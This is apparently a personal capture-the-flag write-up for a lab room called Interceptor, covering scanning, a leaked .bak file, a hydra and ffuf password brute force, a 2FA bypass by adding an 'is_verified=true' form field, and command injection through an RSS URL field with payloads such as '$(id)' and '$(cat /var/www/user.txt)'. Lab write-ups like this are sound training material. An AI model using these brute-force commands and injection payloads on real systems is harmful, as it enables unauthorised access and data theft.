Interceptor.md

`10.112.147.70 target` to /etc/hosts

`sudo nmap -sS -p- target`

PORT   STATE SERVICE
22/tcp open  ssh
53/tcp open  domain
80/tcp open  http

`nmap -sC -sV -p22,53,80 target`

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)

53/tcp open  domain  ISC BIND 9.16.1 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.16.1-Ubuntu
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: MediaHub
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

we will check the webserver while running directory enum

`dirsearch -u http://target`

```bash
[10:17:17] 403 -   271B - /.php
[10:17:23] 301 -   301B - /assets  ->  http://target/assets/                
[10:17:23] 200 -    3KB - /assets/
[10:17:25] 200 -     0B - /config.php                                       
[10:17:25] 302 -     0B - /dashboard.php  ->  login.php                     
[10:17:27] 200 -    85B - /footer.php                                       
[10:17:27] 200 -    1KB - /header.php
[10:17:28] 301 -   305B - /javascript  ->  http://target/javascript/
[10:17:28] 200 -    3KB - /login.php                                        
[10:17:28] 302 -     0B - /logout.php  ->  index.php                        
[10:17:30] 301 -   305B - /phpmyadmin  ->  http://target/phpmyadmin/
[10:17:30] 200 -   15KB - /phpmyadmin/doc/html/index.html                   
[10:17:31] 302 -     0B - /search.php  ->  login.php                        
[10:17:31] 403 -   271B - /server-status/                                   
[10:17:31] 403 -   271B - /server-status                                    
[10:17:33] 301 -   302B - /uploads  ->  http://target/uploads/              
[10:17:33] 200 -   975B - /uploads/                                         
[10:17:33] 200 -   14KB - /phpmyadmin/index.php                             
[10:17:33] 200 -   14KB - /phpmyadmin/ 
```

the most easily accessible are:

#### /uploads
 - there is just an avatar image

#### /assets
 - css and js config
 - a few versions that could potentially be vulnerable

Bootstrap Icons v1.11.1  
Bootstrap  v5.3.0-alpha1  
jQuery JavaScript Library v3.6.3  

the most interesting though:

#### /login and /phpmyadmin
 - this is the main thing we will be targeting
 - we also know of some possible setup.php script, which could contain useful info

the most juicy and probably misconfigured is my admin

looking at the page source, something is very wrong already:

```
PMA_commonParams.setAll({common_query:"",opendb_url:"db_structure.php",lang:"en",server:"1",table:"",db:"",token:"2b7d3b735d6c7b716f6743287268737b",text_dir:"ltr",show_databases_navigation_as_tree:true,pma_text_default_tab:"Browse",pma_text_left_default_tab:"Structure",pma_text_left_default_tab2:false,LimitChars:"50",pftext:"",confirm:true,LoginCookieValidity:"1440",session_gc_maxlifetime:"1440",logged_in:false,is_https:false,rootPath:"/phpmyadmin/",arg_separator:"&",PMA_VERSION:"4.9.5deb2",auth_type:"cookie",user:"root"});
ConsoleEnterExecutes=false
```

so we have user = root and this token to try

if we just input username root, we get a verbose error:

```
Failed to set session cookie. Maybe you are using HTTP instead of HTTPS to access phpMyAdmin.
```

we will fire up BurpSuite to try and see how it works
 
in repeater, we will tamper with the headers, trying to add all the discovered headers until it works

also, this is what is sent at login:

```
set_session=9cfgaol39cg6h7vgnoldd71anf&pma_username=root&pma_password=&server=1&target=index.php&token=39552b6062245e383c336b2d5e2d702e
```

I fiddled with this for over 30 minutes (nothing made the error with not using https go away) and then realised this is probably not it

#### took a hint from google

I am genuinly disgruntled at this

room description:
```
Your task is to assume the role of an attacker and closely observe traffic between the browser and the server. Using your skills, intercept the requests, analyse how the application processes them, and experiment with modifying the data being sent.

If you understand the flow well enough, a small change in the request might be all it takes to bypass the intended controls. Fire up your proxy, intercept the traffic, and see if you can manipulate the requests to take control of the system.
```

actual way to get in:

ask the magical fairy and figure out that you have to put 

`http://target/login.php.bak` in search, which will download a file, where an email with a pasword policy is. 

next time there will be just a blank page and you have to put .json.bak.md.woff to discover secret treasure

jokes apart, next time I will include doubled (and maybe tripled) file extensions

#### continuation

so we have

```
|--------------------------------------------------------------------------
| Developer Note (temporary)
|--------------------------------------------------------------------------
| Admin test account for staging environment
| Email: admin@mediahub.thm
|
| Password policy reminder:
| Admin password follows company format:
| MediaHub + any year
```

this is probably easiest to print on screen and copy to a wordlist using python for example

**prepare yourself for the laziest solution**

script:

```python

for i in range (1970, 2027):
  p = "MediaHub" + str(i)
  print(p)

```

now put it to a wordlist:

`python3 script.py > wordlist.txt`

and straight to hydra

first hydra test:

`hydra -l admin@mediahub.thm -P wordlist.txt target http-post-form "/login.php:email=^USER^&password=^PASS^:F=Invalid credentials'"`

result:

[80][http-post-form] host: target   login: admin@mediahub.thm   password: MediaHub1975
[80][http-post-form] host: target   login: admin@mediahub.thm   password: MediaHub1976
[80][http-post-form] host: target   login: admin@mediahub.thm   password: MediaHub1978
....

the fail condition does not work enough, will ban the size and reduce threads

our problem:

there is also some throttling: "Too many login attempts." - when this happens, our fail condition fails (lol)

after looking at `hydra -U http-post-form`, I went from hydra to ffuf, as we need response size filtering

ffuf -w user.txt:W1,wordlist.txt:W2 -X POST -d "email=W1&password=W2" -H "Content-Type: application/x-www-form-urlencoded" -u http://target/login.php -fs 43-47

ffuf also has a problem, it sees all responses as size 2874, filtering this out means 0 candidate passwords

I could not even continue manually, as the page just displayed too many attempts, whatever I did. So I cleared cookies and went manually from current year downward

the password (bruh): MediaHub2026

it want 2FA code though


request:
```
...
Content-Disposition: form-data; name="otp"

123456
```

response:
```
{"ok":false,"error":"Invalid OTP. Try again.","is_verified":false}
```

hmm..

```
Content-Disposition: form-data; name="ok"

true
```

"invalid otp"

```
Content-Disposition: form-data; name="is_verified"

true
```

response
```
{"ok":true,"message":"OTP verified. Redirecting..."}
```

It took some skill to do this in real time, as we had to be quick with our forwarding and tampering, but we're in. Fsociety is impressed.

we can:
 - upload files (JPG,PNG,GIF), straight into the public /uploads
 - search media (not very interesting for us, other than info gathering)
 - fetch an RSS feed (via valid RSS/ATOM url)


so my first idea is to try and upload revshell.php.jpg 

(if I was more pro, I could probably sneak it in using steganography, but I do not know how to make the server execute hidden text as raw code)


I also viewed site source code and found full code for the feed fetching, with very basic escaping mechanisms. This screams LFI/RFI by tampering with the request in Burpsuite.

this is the escaping logic

```php
function escapeHtml(s) {
  return String(s).replace(/[&<>"']/g, m => ({
    "&":"&amp;","<":"&lt;",">":"&gt;","\"":"&quot;","'":"&#39;"
  }[m]));
}
```
now this screams code execution (we will focus on bash)

we can't use:
 - ampersand
 - ">", "<" (and their &lt, &gt representations)
 - quotes (and &quot)
 - apostrophe


 
```
Content-Disposition: form-data; name="url"

https://google.com$(id)
```

this one also works:
```
https://google.com`id`
```

so we use https://google.com$(cat /var/www/user.txt) and win (there is no root privesc in this one)

the rest is history (we just needed to read some sensitive files)

--the end--

P.S. this is also the end of the Jr. Pentester path, which was a bit rough, sometimes things did not work when they should have and yada yada. If everything worked though, there would be no need for IT jobs. Much love <3
